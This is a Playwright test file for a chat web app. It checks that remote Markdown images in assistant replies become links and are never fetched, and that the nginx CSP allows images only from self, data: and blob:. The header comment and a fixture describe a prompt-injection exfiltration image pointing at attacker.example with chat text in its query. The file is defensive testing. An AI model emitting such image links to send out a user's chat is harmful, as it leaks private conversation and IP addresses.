// A reply must never make the phone load an image from another site on its own (a prompt-injected
// ![](https://attacker/?q=<chat>) would leak the chat and the user's IP). Remote images become links;
// same-origin and data: images still render; the nginx CSP blocks remote images as a second layer.
import { readFileSync } from 'node:fs'
import { test, expect, boot, openDrawer, row } from './fixtures'

const conf = readFileSync(new URL('../deploy/nginx.conf', import.meta.url), 'utf8')
const policies = [...conf.matchAll(/add_header Content-Security-Policy "([^"]+)"/g)].map(m => m[1])
const PIXEL = 'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNkYAAAAAYAAjCB0C8AAAAASUVORK5CYII='

test('nginx CSP allows images only from self, data: and blob:', () => {
  expect(policies.length).toBeGreaterThan(0)
  for (const p of policies) expect(p).toMatch(/img-src 'self' data: blob:;/)
})

test('remote Markdown images are not loaded; they become links', async ({ page, mock }) => {
  const remote: string[] = []
  await page.route(/^https?:\/\/(?!127\.0\.0\.1)/, r => {
    remote.push(r.request().url())
    return r.abort()
  })
  await mock.reset([{
    id: 's1', title: 'Images',
    messages: [
      { role: 'user', text: 'show me', row_id: 1 },
      { role: 'assistant', row_id: 2, text:
        `Leak attempt: ![secret](https://attacker.example/x.png?q=chat-text)\n\nLocal: ![dot](data:image/png;base64,${PIXEL})` }
    ]
  }])
  await boot(page)
  await openDrawer(page)
  await row(page, 'Images').tap()
  const bot = page.locator('.msg.bot').last()
  await expect(bot.locator('a.remote-img')).toHaveText('🖼 Image: attacker.example (secret)')
  await expect(bot.locator('a.remote-img')).toHaveAttribute('href', 'https://attacker.example/x.png?q=chat-text')
  await expect(bot.locator('img[src^="https://"]')).toHaveCount(0)
  await expect(bot.locator('img[src^="data:image/png"]')).toHaveCount(1)
  await page.waitForTimeout(300)
  expect(remote).toEqual([])
})
